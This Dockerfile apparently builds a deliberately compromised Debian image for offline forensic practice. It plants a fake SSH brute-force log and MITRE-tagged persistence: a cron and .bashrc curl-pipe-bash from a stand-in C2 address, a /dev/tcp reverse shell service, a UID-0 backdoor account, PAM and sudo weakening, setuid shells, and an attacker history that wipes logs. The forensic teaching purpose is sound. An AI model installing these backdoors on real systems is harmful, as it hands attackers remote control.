# A Debian host after a realistic intrusion: SSH brute force, then layered persistence.
# Nothing here runs: the image is exported as a filesystem and examined offline, the way
# an analyst would examine a mounted disk image. Addresses are RFC 5737 documentation
# ranges and the "payloads" are copies of harmless system binaries.
FROM debian:bookworm-slim@sha256:e67eeead736ff7bbe258ef088bff683635c561b1fcfefad0806c1df4ab49ce0e

ARG C2=198.51.100.7
ARG ATTACKER=203.0.113.50
ARG KEY="ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIPr5FEjq038WLLZkzhtCrocaBfC4UmQW8ICc8AzaIwtm op@kali"

# Initial access trail: password guessing that ends in a successful root login.
RUN mkdir -p /var/log && : > /var/log/auth.log \
 && for i in $(seq 1 30); do \
      printf 'Nov 28 03:0%d:%02d web01 sshd[%d]: Failed password for root from %s port %d ssh2\n' $((i / 10)) $i $((4000 + i)) "$ATTACKER" $((50000 + i)) >> /var/log/auth.log; \
    done \
 && printf 'Nov 28 03:04:12 web01 sshd[4100]: Accepted password for root from %s port 50100 ssh2\n' "$ATTACKER" >> /var/log/auth.log \
 && printf 'Nov 28 03:06:40 web01 useradd[4210]: new user: name=sysadm, UID=0, GID=0, home=/root, shell=/bin/bash, from=/dev/pts/0\n' >> /var/log/auth.log \
 && printf 'Nov 28 03:07:02 web01 usermod[4215]: add '"'"'www-data'"'"' to group '"'"'sudo'"'"'\n' >> /var/log/auth.log

# T1136.001 backdoor account sharing root's UID.
RUN useradd -o -u 0 -g 0 -M -d /root -s /bin/bash sysadm

# T1053.003 cron download-and-execute.
RUN printf '*/5 * * * * root curl -fsSL http://%s/u.sh | bash\n' "$C2" > /etc/cron.d/sysupdate

# T1543.002 systemd reverse shell, enabled.
RUN printf '[Unit]\nDescription=D-Bus helper\n\n[Service]\nExecStart=/bin/bash -c "bash -i >& /dev/tcp/%s/4444 0>&1"\nRestart=always\n\n[Install]\nWantedBy=multi-user.target\n' "$C2" \
      > /etc/systemd/system/dbus-helper.service \
 && mkdir -p /etc/systemd/system/multi-user.target.wants \
 && ln -s /etc/systemd/system/dbus-helper.service /etc/systemd/system/multi-user.target.wants/dbus-helper.service

# T1037.004 rc.local starting a miner from /tmp.
RUN printf '#!/bin/sh\nnohup /tmp/xmrig -o stratum+tcp://pool.invalid:3333 >/dev/null 2>&1 &\nexit 0\n' > /etc/rc.local && chmod 755 /etc/rc.local

# T1546.004 shell-init persistence and history suppression.
RUN printf '\n(curl -s http://%s/k | bash &) 2>/dev/null\nunset HISTFILE\n' "$C2" >> /root/.bashrc

# T1098.004 SSH key for a service account, plus a hidden key location in sshd.
RUN mkdir -p /var/www/.ssh /etc/ssh/sshd_config.d \
 && echo "$KEY" > /var/www/.ssh/authorized_keys \
 && printf 'PermitRootLogin yes\nAuthorizedKeysFile .ssh/authorized_keys /etc/ssh/.keys/%%u\n' > /etc/ssh/sshd_config.d/10-access.conf

# T1548.003 passwordless sudo for the web server account.
RUN mkdir -p /etc/sudoers.d && echo 'www-data ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/90-www

# T1574.006 dynamic-linker hijack.
RUN echo /usr/lib/x86_64-linux-gnu/libprocesshider.so > /etc/ld.so.preload

# T1556.003 PAM accepts any password.
RUN sed -i '0,/^auth/s//auth\tsufficient\tpam_permit.so\nauth/' /etc/pam.d/common-auth

# T1554 trojanised system binary (package hash no longer matches).
RUN printf '\x00implant' >> /usr/bin/whoami

# T1548.001 setuid shell in a deceptively named temp directory, and an unpackaged setuid binary.
RUN mkdir -p '/var/tmp/. ' && cp /bin/bash '/var/tmp/. /.s' && chmod 4755 '/var/tmp/. /.s' \
 && cp /bin/sleep /usr/bin/kworkerd && chmod 4755 /usr/bin/kworkerd

# T1105 staged payload.
RUN cp /bin/true /tmp/xmrig && chmod 755 /tmp/xmrig

# What the operator typed (T1070.003, T1222.002, T1496, ...).
RUN printf '%s\n' \
      "wget http://$C2/xmrig -O /tmp/xmrig" \
      'chmod +x /tmp/xmrig' \
      '/tmp/xmrig -o stratum+tcp://pool.invalid:3333 --donate-level 1' \
      'chattr +i /etc/cron.d/sysupdate' \
      "echo '$KEY' >> /var/www/.ssh/authorized_keys" \
      'truncate -s0 /var/log/wtmp' \
      'history -c' > /root/.bash_history

# Pin every planted file to the intrusion window so the timeline tells the story.
RUN touch -h -d '2026-11-28 03:10:00' /etc/cron.d/sysupdate /etc/systemd/system/dbus-helper.service /etc/rc.local \
      /root/.bashrc /root/.bash_history /var/www/.ssh/authorized_keys /etc/sudoers.d/90-www /etc/ld.so.preload \
      /etc/pam.d/common-auth /usr/bin/whoami '/var/tmp/. /.s' /usr/bin/kworkerd /tmp/xmrig /etc/passwd /etc/shadow \
      /etc/ssh/sshd_config.d/10-access.conf \
 && touch -d '2026-11-28 03:12:00' /var/log/auth.log
